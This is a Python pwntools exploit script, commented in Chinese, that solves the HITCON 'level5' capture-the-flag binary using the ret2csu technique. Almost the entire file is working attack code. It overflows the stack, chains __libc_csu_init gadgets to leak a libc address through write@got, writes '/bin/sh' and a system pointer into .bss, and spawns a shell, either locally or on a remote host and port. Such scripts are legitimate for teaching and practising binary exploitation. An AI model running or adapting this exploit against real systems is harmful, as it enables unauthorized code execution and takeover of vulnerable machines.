#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2csu —— 64 位下没有 pop rdx / pop rsi / pop rdi 时的“万能 gadget”利用（HITCON level5）。

赛题条件（x86-64 / Partial RELRO / 无 Canary / NX / 无 PIE）：
    vulnerable_function: read(0, rbp-0x80, 0x200) 造成栈溢出，偏移 0x80 + 8 = 136。
    程序只导入了 write / read / __libc_start_main，没有 system，也没有 pop rdi/rsi/rdx。
    但 gcc 生成的 __libc_csu_init 里天然带有两段可组合的 gadget：

    csu_pop  (0x40061a): pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
    csu_call (0x400600): mov rdx, r13
                         mov rsi, r14
                         mov edi, r15d
                         call qword ptr [r12 + rbx*8]
                         add rbx, 1
                         cmp rbx, rbp
                         jne 0x400600
                         add rsp, 8
                         pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret

    令 rbx=0, rbp=1，则 call 只执行一次，随后比较相等跳出循环；
    之后还要吃掉 7 个 qword（1 个 add rsp,8 + 6 个 pop）才轮到下一个返回地址。

两阶段：
    1) csu 调用 write(1, write@got, 8) 泄露 libc 中 write 的真实地址，返回 main；
    2) 计算 libc_base，csu 调用 read(0, bss, 0x100) 写入 "/bin/sh"；
       再 csu 调用 system(bss) 拿 shell。

运行前提：python3 + pwntools；x86-64。
用法：python3 exp_ret2csu.py
"""
from pathlib import Path
import os
import subprocess
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "level5"

context.clear(arch="amd64")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 136
CSU_POP = 0x40061A      # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_CALL = 0x400600     # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]; ...
CSU_FILLER = 7          # add rsp,8 一次 + 6 个 pop


def runtime_libc(path: Path) -> str:
    if os.environ.get("LIBC"):
        return os.environ["LIBC"]
    out = subprocess.check_output(["ldd", str(path)], text=True)
    for line in out.splitlines():
        if "libc.so.6" in line:
            return line.split("=>")[1].split("(")[0].strip()
    raise RuntimeError("未找到 libc.so.6")


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def csu(func, arg1, arg2, arg3):
    """一次完整的 csu 调用：CSU_POP + 六个寄存器 + CSU_CALL + 7 个填充。
    返回地址由调用者紧跟在后面提供（下一段 CSU_POP 或目标函数）。"""
    return flat(
        CSU_POP,
        0, 1,      # rbx=0, rbp=1：循环体只执行一次
        func,      # r12 -> call qword ptr [r12 + rbx*8]
        arg3,      # r13 -> rdx
        arg2,      # r14 -> rsi
        arg1,      # r15 -> edi
        CSU_CALL,
        [0] * CSU_FILLER,
    )


def get_shell(io):
    time.sleep(1.0)
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    libc_path = runtime_libc(BIN)
    libc = ELF(libc_path, checksec=False)
    bss = elf.bss() + 0x400
    log.info(f"libc: {libc_path}")
    log.info(f"write@plt={hex(elf.plt['write'])} write@got={hex(elf.got['write'])} read@plt={hex(elf.plt['read'])} main={hex(elf.sym['main'])} bss={hex(bss)}")

    io = start()

    # ---------- 阶段 1：write(1, write@got, 8) 泄露 ----------
    # 注意：csu 的 call 是“内存间接调用” call [r12+rbx*8]，
    # 所以 r12 必须放 GOT 表项地址（里面存的是真正的函数指针），不能放 @plt。
    payload1 = flat(
        b"A" * OFFSET,
        csu(elf.got["write"], 1, elf.got["write"], 8),
        elf.sym["main"],
    )
    assert b"\n" not in payload1
    io.recvuntil(b"Hello, World\n")
    io.send(payload1)

    leak = u64(io.recvn(8))
    libc_base = leak - libc.sym["write"]
    system = libc_base + libc.sym["system"]
    log.success(f"write leak = {hex(leak)}  libc_base = {hex(libc_base)}  system = {hex(system)}")

    # ---------- 阶段 2：read(0, bss, 0x100) 写入 "/bin/sh" 与 system 指针，再调用 system ----------
    # bss+0x00: "/bin/sh\0"；bss+0x08: system 的地址
    # 第二次 csu 的 r12 = bss+8，于是 call [bss+8] 就是调用 system，rdi = bss 指向 "/bin/sh"。
    payload2 = flat(
        b"A" * OFFSET,
        csu(elf.got["read"], 0, bss, 0x100),
        csu(bss + 8, bss, 0, 0),
        elf.sym["main"],
    )
    assert b"\n" not in payload2
    io.send(payload2)
    time.sleep(0.2)
    io.send(b"/bin/sh\x00" + p64(system))
    get_shell(io)


if __name__ == "__main__":
    main()
